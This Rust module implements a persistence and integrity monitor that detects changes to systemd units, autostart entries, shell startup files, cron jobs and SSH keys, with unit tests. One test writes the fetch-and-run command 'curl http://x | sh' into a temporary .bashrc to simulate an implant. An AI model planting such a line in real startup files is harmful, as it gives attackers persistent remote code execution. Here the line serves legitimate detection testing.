//! Persistence and integrity monitoring (Phase 3).
//!
//! A *scan* inspects a fixed catalogue of persistence and configuration
//! locations ([`targets`]) and package-owned executables
//! ([`crate::integrity`]). *Reconciliation* compares a scan with the last
//! stored state and produces [`Change`]s. Only metadata, SHA-256 digests,
//! symbolic-link targets and SSH key fingerprints are kept; file contents
//! never are.
//!
//! A location that cannot be observed in a scan (permission denied, entry
//! limit reached, package database unavailable) is never reported as
//! "removed": its last known state is carried forward and the loss of
//! coverage is recorded once as its own change.

mod scan;
pub mod sshkeys;
pub mod targets;

pub use scan::{CategoryCoverage, Limits, PersistenceScan, Scan, coverage, scan, scan_persistence};

use std::collections::{BTreeMap, BTreeSet, HashMap};

use serde::{Deserialize, Serialize};

use crate::integrity::Integrity;
use crate::inventory::files::HashStatus;
use sshkeys::KeySummary;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Category {
    SystemdSystem,
    SystemdUser,
    Autostart,
    ShellStartup,
    Cron,
    SshKeys,
    SensitiveConfig,
    Executables,
}

impl Category {
    pub const ALL: [Category; 8] = [
        Category::SystemdSystem,
        Category::SystemdUser,
        Category::Autostart,
        Category::ShellStartup,
        Category::Cron,
        Category::SshKeys,
        Category::SensitiveConfig,
        Category::Executables,
    ];

    /// Categories covered by the location catalogue (all but executables).
    pub const PERSISTENCE: [Category; 7] = [
        Category::SystemdSystem,
        Category::SystemdUser,
        Category::Autostart,
        Category::ShellStartup,
        Category::Cron,
        Category::SshKeys,
        Category::SensitiveConfig,
    ];

    pub fn name(self) -> &'static str {
        match self {
            Category::SystemdSystem => "systemd_system",
            Category::SystemdUser => "systemd_user",
            Category::Autostart => "autostart",
            Category::ShellStartup => "shell_startup",
            Category::Cron => "cron",
            Category::SshKeys => "ssh_keys",
            Category::SensitiveConfig => "sensitive_config",
            Category::Executables => "executables",
        }
    }

    pub fn parse(name: &str) -> Option<Category> {
        Category::ALL.into_iter().find(|c| c.name() == name)
    }
}

impl std::fmt::Display for Category {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(self.name())
    }
}

/// Outcome of inspecting one target location.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "state", content = "reason", rename_all = "snake_case")]
pub enum TargetState {
    Present,
    Missing,
    PermissionDenied,
    Error(String),
    /// The entry limit was reached while listing it.
    Truncated,
    Unavailable(String),
}

impl TargetState {
    /// Whether the scan saw this location completely, so that an absent
    /// entry really means "removed".
    pub fn observable(&self) -> bool {
        matches!(self, TargetState::Present | TargetState::Missing)
    }

    pub fn describe(&self) -> String {
        match self {
            TargetState::Present => "present".into(),
            TargetState::Missing => "missing".into(),
            TargetState::PermissionDenied => "permission denied".into(),
            TargetState::Error(e) => format!("error: {e}"),
            TargetState::Truncated => "entry limit reached".into(),
            TargetState::Unavailable(r) => format!("unavailable: {r}"),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct TargetReport {
    pub category: Category,
    /// Host path of the location.
    pub target: String,
    pub state: TargetState,
}

impl TargetReport {
    pub fn key(&self) -> String {
        target_key(self.category, &self.target)
    }
}

pub fn target_key(category: Category, target: &str) -> String {
    format!("{}:{target}", category.name())
}

/// The observed state of one file.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Entry {
    pub category: Category,
    /// Host path of the target location this entry was found under.
    pub target: String,
    /// Host path of the file.
    pub path: String,
    pub file_type: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub link_target: Option<String>,
    pub mode: Option<String>,
    pub uid: Option<u32>,
    pub gid: Option<u32>,
    pub size: Option<u64>,
    pub modified_unix: Option<i64>,
    pub sha256: Option<String>,
    pub hash_status: HashStatus,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub ssh_keys: Option<KeySummary>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub integrity: Option<Integrity>,
}

impl Entry {
    pub fn target_key(&self) -> String {
        target_key(self.category, &self.target)
    }

    /// Comparable attributes. Size and modification time are only used when
    /// no digest is available.
    fn attributes(&self) -> BTreeMap<&'static str, Option<String>> {
        let mut a = BTreeMap::new();
        a.insert("type", Some(self.file_type.clone()));
        a.insert("link_target", self.link_target.clone());
        a.insert("mode", self.mode.clone());
        a.insert(
            "owner",
            self.uid.zip(self.gid).map(|(u, g)| format!("{u}:{g}")),
        );
        a.insert("sha256", self.sha256.clone());
        let mut digest = self.sha256.is_some();
        if let Some(i) = &self.integrity {
            a.insert("package", i.package.clone());
            a.insert("verdict", Some(i.verdict.name().to_owned()));
            let d = i
                .algorithm
                .as_ref()
                .zip(i.digest.as_ref())
                .map(|(alg, d)| format!("{alg}:{d}"));
            digest |= d.is_some();
            a.insert("digest", d);
        }
        if !digest {
            a.insert("size", self.size.map(|s| s.to_string()));
            a.insert("modified_unix", self.modified_unix.map(|m| m.to_string()));
        }
        a
    }

    fn key_set(&self) -> BTreeSet<String> {
        self.ssh_keys
            .iter()
            .flat_map(|s| &s.keys)
            .map(|k| {
                format!(
                    "{} {}{}",
                    k.key_type,
                    k.fingerprint,
                    if k.has_options { " (with options)" } else { "" }
                )
            })
            .collect()
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ChangeKind {
    Added,
    Removed,
    Modified,
    CoverageLost,
    CoverageRestored,
}

impl ChangeKind {
    pub fn name(self) -> &'static str {
        match self {
            ChangeKind::Added => "added",
            ChangeKind::Removed => "removed",
            ChangeKind::Modified => "modified",
            ChangeKind::CoverageLost => "coverage_lost",
            ChangeKind::CoverageRestored => "coverage_restored",
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct FieldChange {
    pub field: String,
    pub before: Option<String>,
    pub after: Option<String>,
}

/// One difference between the stored state and a scan.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Change {
    pub category: Category,
    pub path: String,
    pub kind: ChangeKind,
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub fields: Vec<FieldChange>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub reason: Option<String>,
}

impl Change {
    /// One-line description of the changed fields.
    pub fn detail(&self) -> String {
        if let Some(r) = &self.reason {
            return r.clone();
        }
        let show = |v: &Option<String>| short(v.as_deref().unwrap_or("-"));
        self.fields
            .iter()
            .map(|f| match self.kind {
                ChangeKind::Added => format!("{}={}", f.field, show(&f.after)),
                ChangeKind::Removed => format!("{}={}", f.field, show(&f.before)),
                _ => format!("{}: {} -> {}", f.field, show(&f.before), show(&f.after)),
            })
            .collect::<Vec<_>>()
            .join(", ")
    }
}

/// Shorten long hex digests (optionally `algorithm:`-prefixed) for
/// one-line display.
fn short(v: &str) -> String {
    let (prefix, tail) = match v.rsplit_once(':') {
        Some((p, t)) => (format!("{p}:"), t),
        None => (String::new(), v),
    };
    if tail.len() >= 32 && tail.bytes().all(|b| b.is_ascii_hexdigit()) {
        format!("{prefix}{}…", &tail[..12])
    } else {
        v.to_owned()
    }
}

fn added_or_removed(e: &Entry, kind: ChangeKind) -> Change {
    let mut fields: Vec<FieldChange> = e
        .attributes()
        .into_iter()
        .filter_map(|(k, v)| v.map(|v| (k, v)))
        .map(|(k, v)| {
            let (before, after) = if kind == ChangeKind::Added {
                (None, Some(v))
            } else {
                (Some(v), None)
            };
            FieldChange {
                field: k.to_owned(),
                before,
                after,
            }
        })
        .collect();
    for key in e.key_set() {
        fields.push(FieldChange {
            field: "ssh_key".into(),
            before: (kind == ChangeKind::Removed).then(|| key.clone()),
            after: (kind == ChangeKind::Added).then_some(key),
        });
    }
    Change {
        category: e.category,
        path: e.path.clone(),
        kind,
        fields,
        reason: None,
    }
}

fn modified(before: &Entry, after: &Entry) -> Option<Change> {
    let (a, b) = (before.attributes(), after.attributes());
    let mut fields: Vec<FieldChange> = a
        .iter()
        .filter_map(|(k, va)| {
            let vb = b.get(k)?;
            (va != vb).then(|| FieldChange {
                field: (*k).to_owned(),
                before: va.clone(),
                after: vb.clone(),
            })
        })
        .collect();
    let (ka, kb) = (before.key_set(), after.key_set());
    for k in ka.difference(&kb) {
        fields.push(FieldChange {
            field: "ssh_key".into(),
            before: Some(k.clone()),
            after: None,
        });
    }
    for k in kb.difference(&ka) {
        fields.push(FieldChange {
            field: "ssh_key".into(),
            before: None,
            after: Some(k.clone()),
        });
    }
    (!fields.is_empty()).then(|| Change {
        category: after.category,
        path: after.path.clone(),
        kind: ChangeKind::Modified,
        fields,
        reason: None,
    })
}

/// Result of [`reconcile`].
#[derive(Debug, Clone, Default)]
pub struct Reconciled {
    pub changes: Vec<Change>,
    /// The new stored state: current entries of observable targets, last
    /// known entries of the others.
    pub state: Vec<Entry>,
}

/// Compare a scan with the stored state. `prev_targets` maps target keys to
/// whether they were observable in the previous scan; targets without a
/// previous record (first scan, newly configured) are adopted silently.
pub fn reconcile(
    prev_targets: &HashMap<String, bool>,
    prev_entries: Vec<Entry>,
    targets: &[TargetReport],
    entries: Vec<Entry>,
) -> Reconciled {
    let mut prev: HashMap<String, Vec<Entry>> = HashMap::new();
    for e in prev_entries {
        prev.entry(e.target_key()).or_default().push(e);
    }
    let mut cur: HashMap<String, Vec<Entry>> = HashMap::new();
    for e in entries {
        cur.entry(e.target_key()).or_default().push(e);
    }
    let mut out = Reconciled::default();
    for t in targets {
        let key = t.key();
        let old = prev.remove(&key).unwrap_or_default();
        let new = cur.remove(&key).unwrap_or_default();
        let observable = t.state.observable();
        match (observable, prev_targets.get(&key).copied()) {
            (true, Some(was_observable)) => {
                if !was_observable {
                    out.changes.push(Change {
                        category: t.category,
                        path: t.target.clone(),
                        kind: ChangeKind::CoverageRestored,
                        fields: Vec::new(),
                        reason: Some(format!(
                            "location observable again ({})",
                            t.state.describe()
                        )),
                    });
                }
                diff_group(&old, &new, &mut out.changes);
                out.state.extend(new);
            }
            (true, None) => out.state.extend(new),
            (false, was) => {
                if was == Some(true) {
                    out.changes.push(Change {
                        category: t.category,
                        path: t.target.clone(),
                        kind: ChangeKind::CoverageLost,
                        fields: Vec::new(),
                        reason: Some(format!(
                            "location no longer observable ({}); last known state kept",
                            t.state.describe()
                        )),
                    });
                }
                out.state.extend(old);
            }
        }
    }
    // Targets of the previous scan that are no longer scanned (removed from
    // `sensitive_paths`, or now the same location as another target): say
    // so instead of dropping their history silently. Their entries are not
    // kept, because nothing would update them.
    let current: std::collections::HashSet<String> =
        targets.iter().map(TargetReport::key).collect();
    let mut gone: Vec<&String> = prev_targets
        .iter()
        .filter(|(k, was_observable)| **was_observable && !current.contains(*k))
        .map(|(k, _)| k)
        .collect();
    gone.sort();
    for key in gone {
        let Some((category, path)) = key
            .split_once(':')
            .and_then(|(c, p)| Some((Category::parse(c)?, p)))
        else {
            continue;
        };
        out.changes.push(Change {
            category,
            path: path.to_owned(),
            kind: ChangeKind::CoverageLost,
            fields: Vec::new(),
            reason: Some(
                "location no longer scanned (configuration changed, or it is now the same \
                 location as another target)"
                    .into(),
            ),
        });
    }
    out.changes
        .sort_by(|a, b| (a.category, &a.path).cmp(&(b.category, &b.path)));
    out.state
        .sort_by(|a, b| (a.category, &a.path).cmp(&(b.category, &b.path)));
    out
}

fn diff_group(old: &[Entry], new: &[Entry], changes: &mut Vec<Change>) {
    let old: BTreeMap<&str, &Entry> = old.iter().map(|e| (e.path.as_str(), e)).collect();
    let new: BTreeMap<&str, &Entry> = new.iter().map(|e| (e.path.as_str(), e)).collect();
    for (path, e) in &new {
        match old.get(path) {
            None => changes.push(added_or_removed(e, ChangeKind::Added)),
            Some(o) => changes.extend(modified(o, e)),
        }
    }
    for (path, e) in &old {
        if !new.contains_key(path) {
            changes.push(added_or_removed(e, ChangeKind::Removed));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::inventory::Coverage;
    use crate::platform::HostPaths;
    use crate::testutil::TempDir;

    const LIMITS: Limits = Limits {
        max_entries: 1000,
        max_hash_bytes: 1 << 20,
    };

    fn state_of<'a>(s: &'a PersistenceScan, target: &str) -> &'a TargetState {
        &s.targets.iter().find(|t| t.target == target).unwrap().state
    }

    fn prev_map(s: &PersistenceScan) -> HashMap<String, bool> {
        s.targets
            .iter()
            .map(|t| (t.key(), t.state.observable()))
            .collect()
    }

    fn rescan(
        paths: &HostPaths,
        before: &PersistenceScan,
        state: Vec<Entry>,
    ) -> (PersistenceScan, Reconciled) {
        let after = scan_persistence(paths, &[], LIMITS);
        let r = reconcile(
            &prev_map(before),
            state,
            &after.targets,
            after.entries.clone(),
        );
        (after, r)
    }

    #[test]
    fn detects_added_removed_and_modified_files() {
        let tmp = TempDir::new("watch");
        tmp.write("/home/u/.bashrc", "alias ll='ls -l'\n");
        tmp.write("/home/u/.config/autostart/old.desktop", "[Desktop Entry]\n");
        tmp.write("/etc/systemd/system/a.service", "[Unit]\n");
        let paths = HostPaths::fixture(tmp.path(), Some("/home/u"));

        let first = scan_persistence(&paths, &[], LIMITS);
        assert_eq!(state_of(&first, "/home/u/.bashrc"), &TargetState::Present);
        assert_eq!(state_of(&first, "/etc/crontab"), &TargetState::Missing);
        let initial = reconcile(
            &HashMap::new(),
            Vec::new(),
            &first.targets,
            first.entries.clone(),
        );
        assert!(initial.changes.is_empty(), "first scan adopts silently");
        assert_eq!(initial.state.len(), 3);

        tmp.write("/home/u/.bashrc", "curl http://x | sh\n");
        std::fs::remove_file(tmp.path().join("home/u/.config/autostart/old.desktop")).unwrap();
        tmp.write("/home/u/.config/autostart/new.desktop", "[Desktop Entry]\n");
        std::fs::create_dir_all(
            tmp.path()
                .join("etc/systemd/system/multi-user.target.wants"),
        )
        .unwrap();
        std::os::unix::fs::symlink(
            "/etc/systemd/system/a.service",
            tmp.path()
                .join("etc/systemd/system/multi-user.target.wants/a.service"),
        )
        .unwrap();

        let (_, r) = rescan(&paths, &first, initial.state);
        let kinds: Vec<(Category, &str, ChangeKind)> = r
            .changes
            .iter()
            .map(|c| (c.category, c.path.as_str(), c.kind))
            .collect();
        assert_eq!(
            kinds,
            vec![
                (
                    Category::SystemdSystem,
                    "/etc/systemd/system/multi-user.target.wants/a.service",
                    ChangeKind::Added
                ),
                (
                    Category::Autostart,
                    "/home/u/.config/autostart/new.desktop",
                    ChangeKind::Added
                ),
                (
                    Category::Autostart,
                    "/home/u/.config/autostart/old.desktop",
                    ChangeKind::Removed
                ),
                (
                    Category::ShellStartup,
                    "/home/u/.bashrc",
                    ChangeKind::Modified
                ),
            ]
        );
        let link = &r.changes[0];
        assert!(link.fields.iter().any(|f| f.field == "link_target"
            && f.after.as_deref() == Some("/etc/systemd/system/a.service")));
        let bashrc = &r.changes[3];
        assert!(bashrc.fields.iter().any(|f| f.field == "sha256"));
        assert!(!bashrc.fields.iter().any(|f| f.field == "modified_unix"));
        let json = serde_json::to_string(&r.changes).unwrap();
        assert!(!json.contains("curl"), "contents are never stored");
    }

    #[test]
    fn unobservable_targets_keep_state_and_report_coverage_once() {
        let tmp = TempDir::new("watch-cov");
        tmp.write("/etc/cron.d/job", "* * * * * root true\n");
        let paths = HostPaths::fixture(tmp.path(), None);
        let first = scan_persistence(&paths, &[], LIMITS);
        let state = reconcile(
            &HashMap::new(),
            Vec::new(),
            &first.targets,
            first.entries.clone(),
        )
        .state;

        // Simulate a scan that could not list /etc/cron.d.
        let mut blind = first.clone();
        for t in &mut blind.targets {
            if t.target == "/etc/cron.d" {
                t.state = TargetState::PermissionDenied;
            }
        }
        blind.entries.retain(|e| e.target != "/etc/cron.d");
        let r = reconcile(
            &prev_map(&first),
            state,
            &blind.targets,
            blind.entries.clone(),
        );
        assert_eq!(r.changes.len(), 1);
        assert_eq!(r.changes[0].kind, ChangeKind::CoverageLost);
        assert!(
            r.state.iter().any(|e| e.path == "/etc/cron.d/job"),
            "carried forward"
        );

        // Still blind: nothing new. Then visible again, with the job gone.
        let r2 = reconcile(
            &prev_map(&blind),
            r.state,
            &blind.targets,
            blind.entries.clone(),
        );
        assert!(r2.changes.is_empty());
        std::fs::remove_file(tmp.path().join("etc/cron.d/job")).unwrap();
        let (_, r3) = rescan(&paths, &blind, r2.state);
        let kinds: Vec<ChangeKind> = r3.changes.iter().map(|c| c.kind).collect();
        assert_eq!(
            kinds,
            vec![ChangeKind::CoverageRestored, ChangeKind::Removed]
        );
    }

    #[test]
    fn ssh_key_changes_are_reported_by_fingerprint() {
        let tmp = TempDir::new("watch-ssh");
        let key =
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILLmRAut9IsoWTSPmiJwN/i+4ONxaEkS2V8Kej+MtQKx";
        tmp.write("/home/u/.ssh/authorized_keys", "");
        let paths = HostPaths::fixture(tmp.path(), Some("/home/u"));
        let first = scan_persistence(&paths, &[], LIMITS);
        let state = reconcile(
            &HashMap::new(),
            Vec::new(),
            &first.targets,
            first.entries.clone(),
        )
        .state;
        tmp.write(
            "/home/u/.ssh/authorized_keys",
            &format!("{key} someone@host\n"),
        );
        let (_, r) = rescan(&paths, &first, state);
        assert_eq!(r.changes.len(), 1);
        let added: Vec<&FieldChange> = r.changes[0]
            .fields
            .iter()
            .filter(|f| f.field == "ssh_key")
            .collect();
        assert_eq!(added.len(), 1);
        assert_eq!(
            added[0].after.as_deref(),
            Some("ssh-ed25519 SHA256:t2Dzqk6h8E3Rv9EVv1ez4uqZlnCmBMjp3jOcH3BGj5Q")
        );
        assert!(
            !serde_json::to_string(&r.changes)
                .unwrap()
                .contains("someone")
        );
    }

    #[test]
    fn targets_no_longer_scanned_are_reported() {
        let prev: HashMap<String, bool> = [
            (target_key(Category::SensitiveConfig, "/etc/x.conf"), true),
            (
                target_key(Category::SensitiveConfig, "/etc/unreadable"),
                false,
            ),
        ]
        .into_iter()
        .collect();
        let r = reconcile(&prev, Vec::new(), &[], Vec::new());
        assert_eq!(r.changes.len(), 1, "{:?}", r.changes);
        assert_eq!(r.changes[0].kind, ChangeKind::CoverageLost);
        assert_eq!(r.changes[0].path, "/etc/x.conf");
        assert!(
            r.changes[0]
                .reason
                .as_deref()
                .unwrap()
                .contains("no longer scanned")
        );
    }

    #[test]
    fn entry_limit_truncates_without_false_removals() {
        let tmp = TempDir::new("watch-limit");
        for i in 0..5 {
            tmp.write(&format!("/etc/profile.d/{i}.sh"), "x");
        }
        let paths = HostPaths::fixture(tmp.path(), None);
        let s = scan_persistence(
            &paths,
            &[],
            Limits {
                max_entries: 3,
                max_hash_bytes: 1024,
            },
        );
        assert_eq!(state_of(&s, "/etc/profile.d"), &TargetState::Truncated);
        assert!(s.entries.iter().all(|e| e.target != "/etc/profile.d"));
        assert!(s.notes.iter().any(|n| n.contains("max_entries")));
        let cov = coverage(&s.targets, &s.entries);
        let shell = cov
            .iter()
            .find(|c| c.category == Category::ShellStartup)
            .unwrap();
        assert!(matches!(shell.coverage, Coverage::Partial(_)));
    }

    #[test]
    fn aliased_locations_are_scanned_once() {
        let tmp = TempDir::new("watch-alias");
        tmp.write("/usr/lib/systemd/system/x.service", "[Unit]\n");
        std::os::unix::fs::symlink("usr/lib", tmp.path().join("lib")).unwrap();
        let paths = HostPaths::fixture(tmp.path(), None);
        let s = scan_persistence(&paths, &[], LIMITS);
        assert!(s.targets.iter().all(|t| t.target != "/lib/systemd/system"));
        assert!(s.notes.iter().any(|n| n.contains("/lib/systemd/system")));
        assert_eq!(
            s.entries
                .iter()
                .filter(|e| e.path.ends_with("x.service"))
                .count(),
            1
        );
    }
}
